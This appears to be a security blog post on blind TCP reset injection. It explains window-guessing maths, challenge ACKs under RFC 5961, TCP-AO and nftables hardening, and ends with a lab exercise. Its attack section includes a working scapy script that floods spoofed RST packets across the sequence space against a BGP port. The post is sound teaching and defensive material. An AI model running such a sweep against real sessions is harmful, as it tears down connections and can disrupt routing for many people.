---
title: "TCP RST injection and hijacking: windows, challenge ACKs and RFC 5961"
description: "How an attacker closes or hijacks a TCP connection without seeing it, how many packets it takes to guess the window, and how challenge ACKs, TCP-AO and nftables filters shrink the surface."
slug: "tcp-reset-injection-rfc5961"
date: 2026-11-12T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Hardening
    - Linux
    - Firewall
keywords:
    - TCP RST injection
    - blind in-window attack
    - challenge ACK
    - RFC 5961
    - TCP-AO
    - session hijacking
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "RFC 5961 — Improving TCP's Robustness to Blind In-Window Attacks"
    description: "The changes to RST, SYN and ACK handling that introduce challenge ACKs."
    website: https://www.rfc-editor.org/rfc/rfc5961
  - title: "RFC 4953 — Defending TCP Against Spoofing Attacks"
    description: "Analysis of TCP spoofing threats and countermeasures."
    website: https://www.rfc-editor.org/rfc/rfc4953
  - title: "RFC 5925 — The TCP Authentication Option"
    description: "TCP-AO, the successor to TCP-MD5 for protecting long-lived sessions such as BGP."
    website: https://www.rfc-editor.org/rfc/rfc5925
  - title: "Linux kernel — IP sysctl"
    description: "Documentation of tcp_challenge_ack_limit and the other TCP parameters."
    website: https://www.kernel.org/doc/html/latest/networking/ip-sysctl.html
---

## Why it matters

TCP trusts numbers. A segment is accepted if the address, ports and **sequence number** look right: there is no other authentication. Whoever manages to forge a plausible packet can **reset** a connection (`RST`), inject data or, in the worst cases, hijack the session. You don't need to be *man in the middle*: guessing is enough.

The ideal targets are **long and predictable** sessions: BGP between routers, backup transfers, SSH tunnels or VPN over TCP. A well-placed reset on a BGP session brings down routes, with cascading effects (see [RTBH and Flowspec]({{< relref "post/rtbh-bgp-flowspec-ddos-mitigation" >}})). *Off-path* attacks are described in [RFC 4953](https://www.rfc-editor.org/rfc/rfc4953); the modern answer is [RFC 5961](https://www.rfc-editor.org/rfc/rfc5961).

## How it works

The receiver keeps a **receive window** $W$: it accepts segments with a sequence number $s$ such that

$$RCV.NXT \le s < RCV.NXT + W$$

Before RFC 5961 a `RST` with *any* $s$ *inside the window* closed the connection. If the attacker knows the 4-tuple (IPs and ports) but not the sequence number, they must cover the 32-bit space in steps of $W$:

$$N_{\text{medio}} \approx \frac{2^{32}}{2W}, \qquad W = 65535 \Rightarrow N \approx 32\,800 \text{ pacchetti}$$

At 100 kpps that is about 0.3 seconds. With window scaling ($W$ of several MB) the number drops further. Ephemeral ports add entropy ($\sim 2^{14}$–$2^{16}$ values), but for well-known server-side ports, such as BGP's 179, the attacker only has to guess the client port.

```mermaid
sequenceDiagram
    participant A as Client
    participant S as Server
    participant X as Attacker (off-path)
    A->>S: ESTABLISHED, seq known only to A and S
    X->>S: spoofed RST (src=A), seq=guess
    alt seq outside the window
        S-->>X: ignored
    else seq inside the window (pre-5961)
        S->>S: connection closed
    end
    Note over S: RFC 5961: RST accepted only if seq == RCV.NXT
```

## The attack

With `scapy`, a *blind* reset on a session whose 4-tuple we know (in a lab, our own) is a matter of one loop. **Only on lab networks** you control.

```python
from scapy.all import IP, TCP, send

SRC, DST = "10.0.0.2", "10.0.0.1"   # client, server (lab)
SPORT, DPORT = 40000, 179
WIN = 65535

def sweep():
    for seq in range(0, 2**32, WIN):
        pkt = IP(src=SRC, dst=DST) / TCP(sport=SPORT, dport=DPORT,
                                         flags="R", seq=seq)
        send(pkt, verbose=False)

sweep()
```

On the server you see the closure with `ss -tn state established '( dport = :40000 )'`, which at some point stops listing the connection. A nastier variant: an in-window `SYN` on an existing connection made many implementations reset; an in-window `ACK` allowed inferring the sequence number (a *side channel* on the challenge ACK counters, discovered in 2016, CVE-2016-5696).

## The defence

**1. RFC 5961, already in the kernel.** A `RST` is accepted only with exactly $s = RCV.NXT$; if it is only *in window* the receiver replies with a **challenge ACK**, and the real peer, if it really wanted to reset, resends the `RST` with the correct number. The search space goes back to $2^{32}$ per packet. Watch the limit on challenge ACKs: when it was shared by the whole system, it was itself the side channel (CVE-2016-5696). Recent kernels have fixed this, so just do not bring it back:

```bash
# /etc/sysctl.d/90-tcp-robust.conf
# tcp_challenge_ack_limit: leave it alone. On recent kernels the default is already "no global limit"
net.ipv4.tcp_rfc1337 = 1
net.ipv4.conf.all.rp_filter = 1
```

**2. Authenticate segments.** For routing sessions use **TCP-AO** ([RFC 5925](https://www.rfc-editor.org/rfc/rfc5925)), which replaces TCP-MD5 with modern algorithms and key rotation; alternatively, GTSM (TTL 255) to limit the source to direct neighbours. For everything else, move sensitive traffic into TLS or a tunnel ([WireGuard]({{< relref "post/wireguard-vpn" >}})): a spoofed reset does not break an encryption layer, but it still interrupts the transport underneath, so you need sensible timeouts and *reconnect*.

**3. Filters at the perimeter.** Drop what is invalid and block ingress spoofing ([BCP38]({{< relref "post/anti-spoofing-bcp38-urpf" >}})):

```nft {hl_lines=[6,8,10]}
table inet filter {
  chain input {
    type filter hook input priority 0; policy drop;
    ct state established,related accept
    iif "lo" accept
    ct state invalid drop
    tcp dport 179 ip saddr 10.0.0.2 ip ttl 255 accept
    tcp dport 179 drop
    tcp flags rst ct state new drop
    limit rate 10/second log prefix "tcp-anomaly " counter
  }
}
```

Line 6 removes out-of-state segments (RST/ACK with no known connection), line 8 closes the BGP port to anyone who is not the peer, line 10 limits logging so it does not become a DoS vector against the log.

## Lab

In a containerlab lab with two nodes and a persistent `nc` session between them:

1. Start `nc -l 5000` on the server and `nc 10.0.0.1 5000` from the client; note the 4-tuple with `ss -tni`.
2. From a third node launch `sweep()` with the correct `SPORT` and `DPORT`. How many packets are needed before the reset? Compare with $N$.
3. Repeat while watching challenge ACKs with `tcpdump -ni eth0 'tcp[tcpflags] & tcp-ack != 0'`. Does the reset still succeed?

{{< rawhtml >}}
<details><summary>Solution</summary>
<p>After 2) the reset arrives on average after about $2^{32}/(2W)$ packets (tens of thousands with $W=65535$); the exact number varies because the starting point is random. On a modern kernel with RFC 5961 step 2 does <em>not</em> close the session: the server answers every in-window RST with a challenge ACK and the attacker, who cannot see the traffic, cannot use it. To succeed they would have to guess the exact value, probability $2^{-32}$ per packet. The lab confirms that RFC 5961 protection alone moves the attack from "seconds" to "practically impossible off-path", and that TCP-AO is still needed against on-path attackers.</p>
</details>
{{< /rawhtml >}}

## Conclusion

Blind resets are a textbook example of how a 1981 design choice (accept any in-window `RST`) becomes a vulnerability when windows grow and bandwidth increases. Today the kernel already does most of the work (RFC 5961), but critical sessions need authentication (TCP-AO), TTL and anti-spoofing filters.

**Next in the series:** a new deep dive on the network perimeter · [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
